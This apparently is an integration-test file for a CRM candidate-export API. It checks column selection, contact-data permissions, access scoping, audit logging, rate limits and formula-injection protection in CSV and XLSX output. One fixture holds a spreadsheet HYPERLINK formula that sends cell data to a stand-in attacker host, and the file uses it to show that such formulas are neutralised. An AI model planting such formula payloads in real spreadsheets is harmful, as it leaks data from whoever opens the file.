import { randomUUID } from "node:crypto";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { Client, Pool } from "pg";
import { generateKeyPair } from "jose";
import JSZip from "jszip";
import { migrate } from "@globe-bridge/database";
import { buildApp } from "./server";
import { hashPassword } from "./security";
import { EXPORT_COLUMNS } from "./export-candidates";

// The Export Center: only the chosen columns are ever read, phone and email need their own permission for every row,
// a spreadsheet can never run a formula, and a person's export follows their own access. Synthetic people only.
const adminUrl = process.env["TEST_DATABASE_URL"];
if (!adminUrl && process.env["CI"]) throw new Error("TEST_DATABASE_URL is required in CI");
if (adminUrl && !/\/gb_test[a-z0-9_]*(\?|$)/.test(adminUrl)) throw new Error("Refusing to run: TEST_DATABASE_URL must point at a database named gb_test*");

const DB = "gb_test_export";
const ORIGIN = "https://crm.test";
const BROWSER = { "x-gb-csrf": "1", origin: ORIGIN };
const PW = "Tr0ub4dor&3-correct-horse";
const withDb = (url: string, name: string, user?: string, pass?: string) => {
  const u = new URL(url);
  u.pathname = "/" + name;
  if (user) { u.username = user; u.password = pass ?? ""; }
  return u.toString();
};
const FORMULA_NAME = `=HYPERLINK("http://evil.example/?q="&A1,"click")`;

describe.skipIf(!adminUrl)("API: export center", () => {
  let admin: Client;
  let appPool: Pool;
  let authPool: Pool;
  let app: Awaited<ReturnType<typeof buildApp>>;
  let jwt: Awaited<ReturnType<typeof generateKeyPair>>;
  const appConfig = (over: Record<string, unknown> = {}) => ({
    appPool, authPool, jwt, mfaKey: Buffer.alloc(32, 9), now: () => new Date(),
    accessTtlSec: 600, refreshIdleSec: 86_400, refreshAbsoluteSec: 86_400, maxFailedAttempts: 5, accountMaxFailedAttempts: 50, lockoutSec: 900,
    allowedOrigins: [ORIGIN], cookieSecure: true, trustProxy: false, rateLimit: { global: 100_000, login: 100_000, public: 100_000 }, logger: false, exportRateLimit: 100_000, ...over,
  });
  const E1 = randomUUID();
  const ids = { owner: randomUUID(), alice: randomUUID(), carol: randomUUID(), bob: randomUUID(), dave: randomUUID() };
  type Who = keyof typeof ids;
  const tokens = {} as Record<Who, string>;
  const c = {} as Record<string, string>;
  const exp = (who: Who, payload: object) => app.inject({ method: "POST", url: "/api/v1/exports/candidates", headers: { authorization: `Bearer ${tokens[who]}`, ...BROWSER }, payload });
  const csvLines = (r: { rawPayload: Buffer }) => r.rawPayload.subarray(3).toString("utf8").trimEnd().split("\r\n");

  const cand = async (owner: string, given: string, family: string, extra: Record<string, unknown> = {}) => {
    const id = randomUUID();
    await admin.query(
      `INSERT INTO candidates (id, legal_entity_id, file_no, given_names, family_name, creator_user_id, owner_user_id, sex, nationality, profession, destination_country, passport_expiry, date_of_birth, father_given_names, father_family_name)
       VALUES ($1,$2,gb.next_file_no($2),$3,$4,$5,$5,$6,'TN','Welder','AL','2031-05-20','1990-04-12',$7,$8)`,
      [id, E1, given, family, owner, extra["sex"] ?? "male", extra["father"] ?? null, extra["fatherFamily"] ?? null]);
    return id;
  };
  const contact = (candidate: string, kind: string, value: string, creator: string) =>
    admin.query("INSERT INTO candidate_contacts (candidate_id, kind, value_raw, value_norm, is_primary, creator_user_id) VALUES ($1,$2,$3,$3,true,$4)", [candidate, kind, value, creator]);

  beforeAll(async () => {
    const root = new Client({ connectionString: adminUrl });
    await root.connect();
    await root.query(`DROP DATABASE IF EXISTS ${DB} WITH (FORCE)`);
    await root.query(`CREATE DATABASE ${DB}`);
    await root.end();
    admin = new Client({ connectionString: withDb(adminUrl!, DB) });
    await admin.connect();
    await migrate(admin);
    await admin.query("ALTER ROLE gb_app LOGIN PASSWORD 'test-only-app-login'");
    await admin.query("ALTER ROLE gb_auth LOGIN PASSWORD 'test-only-auth-login'");
    await admin.query("INSERT INTO legal_entities (id, name) VALUES ($1, 'Test Entity')", [E1]);
    const hash = await hashPassword(PW);
    for (const [k, id] of Object.entries(ids)) {
      await admin.query("INSERT INTO users (id, email, display_name, is_owner) VALUES ($1,$2,$3,$4)", [id, `${k}@export.test`, k, k === "owner"]);
      await admin.query("INSERT INTO user_credentials (user_id, password_hash) VALUES ($1,$2)", [id, hash]);
    }
    await admin.query("INSERT INTO scope_grants (user_id, permission, scope_kind) VALUES ($1,'*:*','all')", [ids.owner]);
    const grant = (u: string, perms: string[]) => Promise.all(perms.flatMap((p) => ["created", "assigned"].map((s) => admin.query("INSERT INTO scope_grants (user_id, permission, scope_kind) VALUES ($1,$2,$3)", [u, p, s]))));
    await grant(ids.alice, ["candidate:view", "candidate:export", "document:view"]);                         // may export, may NOT export contacts
    await grant(ids.carol, ["candidate:view", "candidate:export", "candidate:export_contacts", "document:view"]);
    await grant(ids.bob, ["candidate:view", "candidate:export", "candidate:export_contacts"]);                // another person's records
    await grant(ids.dave, ["candidate:view"]);                                                                // may view, may not export

    c["a1"] = await cand(ids.alice, "Samir", "Ben Salah", { father: "Ahmed", fatherFamily: "Ben Salah" });
    c["a2"] = await cand(ids.alice, "Layla", "Trabelsi", { sex: "female" });
    c["formula"] = await cand(ids.alice, FORMULA_NAME, "Mallory");
    c["arabic"] = await cand(ids.alice, "سمير", "بن صالح");
    c["b1"] = await cand(ids.bob, "Bobby", "Elsewhere");
    c["c1"] = await cand(ids.carol, "Carla", "Contactable");
    c["d1"] = await cand(ids.dave, "Dana", "ViewOnly");                                                     // dave sees this one, but may not export it
    for (const [cid, owner] of [[c["a1"]!, ids.alice], [c["a2"]!, ids.alice], [c["b1"]!, ids.bob], [c["c1"]!, ids.carol]] as const) {
      await contact(cid, "phone", "+355684451527", owner);
      await contact(cid, "email", `person.${cid.slice(0, 6)}@example.test`, owner);
    }
    await admin.query("INSERT INTO candidate_documents (candidate_id, kind, version_no, content_type, byte_size, sha256, original_name, data, uploaded_by) VALUES ($1,'passport_scan',1,'application/pdf',9,$2,'p.pdf',$3,$4)",
      [c["a1"], "a".repeat(64), Buffer.from("%PDF-1.4\n"), ids.alice]);

    appPool = new Pool({ connectionString: withDb(adminUrl!, DB, "gb_app", "test-only-app-login"), max: 8 });
    authPool = new Pool({ connectionString: withDb(adminUrl!, DB, "gb_auth", "test-only-auth-login"), max: 4 });
    jwt = await generateKeyPair("EdDSA", { crv: "Ed25519" });
    app = await buildApp(appConfig());
    await app.ready();
    for (const k of Object.keys(ids) as Who[]) {
      const r = await app.inject({ method: "POST", url: "/api/v1/auth/login", headers: BROWSER, payload: { email: `${k}@export.test`, password: PW } });
      if (r.statusCode !== 200) throw new Error(`login ${k}: ${r.statusCode}`);
      tokens[k] = JSON.parse(r.body).accessToken;
    }
  }, 90_000);
  afterAll(async () => { await app?.close(); await appPool?.end(); await authPool?.end(); await admin?.end(); });

  it("exports the chosen columns in the order asked, in the order of the selection, as CSV with a byte-order mark", async () => {
    const r = await exp("alice", { ids: [c["a2"], c["a1"]], columns: ["fileNo", "familyName", "givenNames", "sex", "fatherName", "documents"], format: "csv" });
    expect(r.statusCode).toBe(200);
    expect(r.headers["content-type"]).toBe("text/csv; charset=utf-8");
    expect(r.headers["content-disposition"]).toMatch(/^attachment; filename="candidates-\d{8}\.csv"$/);
    expect(r.headers["cache-control"]).toBe("no-store");
    expect([...r.rawPayload.subarray(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
    const lines = csvLines(r);
    expect(lines[0]).toBe("File no,Family name,Given names,Sex,Father,Documents on file");
    expect(lines[1]).toMatch(/^GB-\d{4}-\d+,Trabelsi,Layla,Female,,$/);                         // the second pick comes first, as selected
    expect(lines[2]).toMatch(/^GB-\d{4}-\d+,Ben Salah,Samir,Male,Ahmed Ben Salah,passport_scan$/);
    expect(lines).toHaveLength(3);
  });

  it("a column that was not chosen is not in the file at all: no phone, no email, no passport number, whatever the data holds", async () => {
    const r = await exp("carol", { ids: [c["c1"]], columns: ["fileNo", "givenNames"], format: "csv" });   // carol MAY export contacts, but did not ask
    const text = r.rawPayload.toString("utf8");
    expect(text).not.toMatch(/355684451527|@example\.test|passport/i);
    expect(csvLines(r)).toHaveLength(2);
  });

  it("phone and email need their own permission for every exported candidate; without it nothing is exported", async () => {
    const refused = await exp("alice", { ids: [c["a1"]], columns: ["fileNo", "phone"], format: "csv" });
    expect(refused.statusCode).toBe(403);
    expect(JSON.parse(refused.body).error.code).toBe("export.contacts_forbidden");
    expect(refused.body).not.toMatch(/355684451527|@example\.test/);
    const mixed = await exp("owner", { ids: [c["a1"], c["b1"]], columns: ["fileNo", "email"], format: "csv" });
    expect(mixed.statusCode).toBe(200);                                                           // the owner may, for all
    const ok = await exp("carol", { ids: [c["c1"]], columns: ["fileNo", "phone", "email"], format: "csv" });
    expect(ok.statusCode).toBe(200);
    expect(csvLines(ok)[1]).toMatch(/^GB-\d{4}-\d+,\+355684451527,person\.[0-9a-f]{6}@example\.test$/);
  });

  it("a person's export follows their own access: others' candidates are left out and counted, never named", async () => {
    const r = await exp("alice", { ids: [c["a1"], c["b1"], randomUUID()], columns: ["fileNo", "givenNames", "familyName"], format: "csv" });
    expect(r.statusCode).toBe(200);
    expect(r.headers["x-gb-skipped"]).toBe("2");
    const text = r.rawPayload.toString("utf8");
    expect(text).toContain("Samir");
    expect(text).not.toMatch(/Bobby|Elsewhere/);
    const none = await exp("dave", { ids: [c["d1"]], columns: ["fileNo"], format: "csv" });        // his own candidate: he may view it, but not export it
    expect(none.statusCode).toBe(403);
    expect(JSON.parse(none.body).error.code).toBe("export.nothing_allowed");
    expect(none.body).not.toMatch(/Dana/);
    expect((await exp("dave", { ids: [c["a1"]], columns: ["fileNo"], format: "csv" })).statusCode).toBe(403);   // and someone else's is not even visible
    expect((await exp("alice", { ids: [c["b1"]], columns: ["fileNo"], format: "csv" })).statusCode).toBe(403);
    await admin.query("UPDATE candidates SET archived_at = now() WHERE id = $1", [c["a2"]]);
    expect((await exp("alice", { ids: [c["a2"], c["a1"]], columns: ["givenNames"], format: "csv" })).headers["x-gb-skipped"]).toBe("1");   // archived: left out
    await admin.query("UPDATE candidates SET archived_at = NULL WHERE id = $1", [c["a2"]]);
  });

  it("a candidate whose name is a formula cannot attack whoever opens the file", async () => {
    const csv = await exp("alice", { ids: [c["formula"]], columns: ["givenNames", "familyName"], format: "csv" });
    const line = csvLines(csv)[1]!;
    expect(line.startsWith(`"'=HYPERLINK(`)).toBe(true);                                         // a leading apostrophe: shown as text, never evaluated
    expect(line).not.toMatch(/^"?=/);
    const xlsx = await exp("alice", { ids: [c["formula"]], columns: ["givenNames", "familyName"], format: "xlsx" });
    const sheet = await (await JSZip.loadAsync(xlsx.rawPayload)).file("xl/worksheets/sheet1.xml")!.async("string");
    expect(sheet).not.toMatch(/<f[ >]/);                                                         // a string cell, not a formula
    expect(sheet).toContain("HYPERLINK");
  });

  it("Excel output is a real workbook; Arabic asks for Arabic headings and a right-to-left sheet; Arabic names survive", async () => {
    const r = await exp("alice", { ids: [c["arabic"]], columns: ["fileNo", "givenNames", "familyName", "sex"], format: "xlsx", language: "ar" });
    expect(r.statusCode).toBe(200);
    expect(r.headers["content-type"]).toBe("application/vnd.openxmlformats-officedocument.spreadsheetml.sheet");
    expect(r.headers["content-disposition"]).toMatch(/\.xlsx"$/);
    const zip = await JSZip.loadAsync(r.rawPayload);
    const sheet = await zip.file("xl/worksheets/sheet1.xml")!.async("string");
    expect(sheet).toContain("رقم الملف");
    expect(sheet).toContain("سمير");
    expect(sheet).toContain("بن صالح");
    expect(sheet).toContain("ذكر");
    expect(sheet).toContain(`rightToLeft="1"`);
  });

  it("refuses bad requests: no picks, too many, unknown or duplicate columns (the passport number is not a column), extra fields", async () => {
    const base = { ids: [c["a1"]], columns: ["fileNo"], format: "csv" };
    expect((await exp("alice", { ...base, ids: [] })).statusCode).toBe(422);
    expect((await exp("alice", { ...base, ids: Array.from({ length: 201 }, () => randomUUID()) })).statusCode).toBe(422);
    expect((await exp("alice", { ...base, ids: [c["a1"], c["a1"]] })).statusCode).toBe(422);
    expect((await exp("alice", { ...base, columns: [] })).statusCode).toBe(422);
    expect((await exp("alice", { ...base, columns: ["passportNumber"] })).statusCode).toBe(422);
    expect((await exp("alice", { ...base, columns: ["fileNo", "fileNo"] })).statusCode).toBe(422);
    expect((await exp("alice", { ...base, format: "pdf" })).statusCode).toBe(422);
    expect((await exp("alice", { ...base, sql: "select 1" })).statusCode).toBe(422);
    expect((await exp("alice", { ...base, ids: ["not-a-uuid"] })).statusCode).toBe(422);
    expect(EXPORT_COLUMNS.some((x) => /passport.?number|number$/i.test(x) && x !== "fileNo")).toBe(false);
    expect((await app.inject({ method: "POST", url: "/api/v1/exports/candidates", headers: BROWSER, payload: base })).statusCode).toBe(401);
  });

  it("every export is in the audit trail with what was asked for, and never a value", async () => {
    const rows = (await admin.query("SELECT actor_id, detail FROM audit_events WHERE action = 'export.candidates' ORDER BY id")).rows;
    expect(rows.length).toBeGreaterThanOrEqual(8);
    const carol = rows.filter((r) => r.actor_id === ids.carol).map((r) => r.detail);
    expect(carol.some((d) => d.includedContacts === true && d.columns.includes("phone"))).toBe(true);
    expect(carol.some((d) => d.includedContacts === false)).toBe(true);
    const text = JSON.stringify(rows);
    expect(text).not.toMatch(/Samir|Layla|355684451527|example\.test|HYPERLINK/);
  });

  it("exports are rate-limited per minute (each one reads many records and builds a file)", async () => {
    const strict = await buildApp(appConfig({ exportRateLimit: 3 }));
    await strict.ready();
    try {
      const go = () => strict.inject({ remoteAddress: "203.0.113.7", method: "POST", url: "/api/v1/exports/candidates", headers: { authorization: `Bearer ${tokens.carol}`, ...BROWSER }, payload: { ids: [c["c1"]], columns: ["fileNo"], format: "csv" } });
      expect([(await go()).statusCode, (await go()).statusCode, (await go()).statusCode]).toEqual([200, 200, 200]);
      expect((await go()).statusCode).toBe(429);
    } finally { await strict.close(); }
  });
});
